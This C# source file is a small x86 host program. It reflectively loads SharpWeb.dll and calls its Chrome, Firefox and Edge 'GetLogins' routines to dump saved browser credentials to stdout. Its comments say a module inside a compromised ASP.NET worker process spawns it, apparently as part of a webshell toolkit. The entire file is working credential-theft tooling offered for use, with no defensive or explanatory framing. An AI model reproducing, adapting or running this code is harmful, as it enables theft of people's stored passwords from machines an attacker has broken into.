// WsSharpWeb.exe - x86 .NET 2.0 host for SharpWeb.dll
// (SharpWeb.dll is marked 32BITREQUIRED, so it cannot be loaded in a 64-bit
// w3wp/ASP.NET process directly). The sharpweb module stages SharpWeb.dll on
// demand and spawns this tiny helper with its path.
// Usage: WsSharpWeb.exe <path-to-SharpWeb.dll> [all|firefox|chrome|edge]
using System;
using System.Collections;
using System.IO;
using System.Reflection;
using System.Text;

internal static class WsSharpWebHost
{
    private static void CallGetLogins(Assembly asm, string typeName, StringBuilder sb)
    {
        try
        {
            Type t = asm.GetType(typeName, false);
            if (t == null) return;
            MethodInfo m = t.GetMethod("GetLogins", new Type[] { typeof(StringBuilder) });
            if (m != null)
            {
                m.Invoke(null, new object[] { sb });
                return;
            }
            m = t.GetMethod("GetLogins", new Type[] { typeof(StringBuilder), typeof(string) });
            if (m != null) m.Invoke(null, new object[] { sb, "" });
        }
        catch (Exception e)
        {
            Exception cur = e;
            while (cur.InnerException != null && cur.InnerException != cur) cur = cur.InnerException;
            sb.AppendLine("[" + typeName + "] " + cur.GetType().Name + ": " + cur.Message);
        }
    }

    private static int Main(string[] args)
    {
        try
        {
            if (args == null || args.Length < 1 || !File.Exists(args[0]))
            {
                Console.Error.WriteLine("usage: WsSharpWeb.exe <SharpWeb.dll> [all|firefox|chrome|edge]");
                return 2;
            }
            string mode = args.Length >= 2 ? args[1].Trim().ToLowerInvariant() : "all";
            byte[] bytes = File.ReadAllBytes(args[0]);
            Assembly asm = Assembly.Load(bytes);
            byte[] result = null;
            if (mode == "all" || mode == "full" || mode.Length == 0)
            {
                Type runType = asm.GetType("SharpWeb.Run", true);
                Hashtable parameters = new Hashtable();
                parameters["sessionTable"] = new Hashtable();
                object instance = Activator.CreateInstance(runType);
                MethodInfo eq = runType.GetMethod("Equals", new Type[] { typeof(object) });
                eq.Invoke(instance, new object[] { parameters });
                runType.GetMethod("ToString").Invoke(instance, null);
                result = parameters["result"] as byte[];
            }
            if (result == null || result.Length == 0)
            {
                StringBuilder sb = new StringBuilder();
                if (mode == "all" || mode == "full" || mode == "chrome")
                    CallGetLogins(asm, "SharpChrome.Chrome", sb);
                if (mode == "all" || mode == "full" || mode == "firefox")
                    CallGetLogins(asm, "SharpFox.FireFox", sb);
                if (mode == "all" || mode == "full" || mode == "edge")
                    CallGetLogins(asm, "SharpEdge.Edge", sb);
                result = Encoding.UTF8.GetBytes(sb.ToString());
            }
            Stream stdout = Console.OpenStandardOutput();
            stdout.Write(result, 0, result.Length);
            stdout.Flush();
            return 0;
        }
        catch (Exception e)
        {
            Exception cur = e;
            while (cur.InnerException != null && cur.InnerException != cur) cur = cur.InnerException;
            Console.Error.WriteLine(cur.GetType().Name + ": " + cur.Message);
            return 1;
        }
    }
}
